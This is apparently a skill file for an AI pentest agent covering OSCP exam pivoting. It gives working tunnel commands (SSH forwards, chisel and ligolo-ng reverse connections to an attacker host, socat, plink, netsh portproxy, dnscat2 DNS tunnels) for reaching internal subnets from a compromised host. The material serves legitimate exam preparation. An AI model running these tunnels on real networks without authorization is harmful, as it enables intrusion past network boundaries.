---
name: oscp-pivoting
description: Build tunnels and pivot deeper into OSCP/OSCP+ networks without Metasploit autoroute (banned). Use the instant a compromised host reveals a second NIC or an internal-only port, so you can reach the next subnet and update the network map.
---

# OSCP Pivoting & Tunneling (no Metasploit autoroute)

The moment a host shows a 2nd interface (`ip a` / `ipconfig /all`) or an internal-only listener, build a tunnel and redraw the network map. In the exam, the AD set is usually gated behind a pivot — treat the first dual-homed box as the gateway.

## SSH (when you have shell creds on the pivot)
- Dynamic SOCKS (forward): `ssh -fN -D 1080 user@pivot`
  - then `proxychains -q nmap -sT -Pn -p 445,3389 <internal>` (SOCKS carries TCP connect only, so `-sT -Pn`).
- Local forward one port: `ssh -fN -L 3389:<internal>:3389 user@pivot`
- Remote forward (expose your service to the internal net): `ssh -fN -R 8080:127.0.0.1:80 user@pivot`
- Remote dynamic SOCKS when the pivot CAN'T bind inbound (egress-only): on pivot `ssh -fN -R 1080 user@attacker`, proxychains points at your own :1080.

## chisel (no SSH / Windows pivot)
- Attacker: `chisel server -p 8000 --reverse`
- Pivot: `chisel client <attacker>:8000 R:1080:socks` → SOCKS5 on attacker:1080 → proxychains.

## ligolo-ng (preferred — real tun, native tools, no proxychains)
- Attacker: `ip tuntap add user $USER mode tun ligolo; ip link set ligolo up; ./proxy -selfcert`
- Agent on pivot: `./agent -connect <attacker>:11601 -ignore-cert`
- In proxy console: `session`, then `ifconfig` to read the subnet, then on attacker `ip route add <subnet>/24 dev ligolo`. Now nmap/impacket/evil-winrm hit the internal net directly.

## socat / Windows / DNS
- socat relay: `socat TCP-LISTEN:3389,fork,reuseaddr TCP:<internal>:3389`
- Windows plink: `plink.exe -ssh -D 1080 user@attacker` (reverse SOCKS).
- Windows native portproxy: `netsh interface portproxy add v4tov4 listenport=3389 connectaddress=<internal> connectport=3389`
- DNS-only egress: dnscat2 (`dnscat2-server <dom>` / `dnscat --dns server=<you>`).

## Always verify before scanning through
Test one known-good port first: `proxychains -q nc -zv <internal> 445`. A broken tunnel makes a whole scan look "filtered" and wastes exam time. Remember: no Metasploit autoroute — build explicit tunnels, and note that pivoting gates the AD set.

Sources: adapted from the operator's Hanes methodology and public references (0xSteph/pentest-ai-agents MIT); techniques only, no code copied.
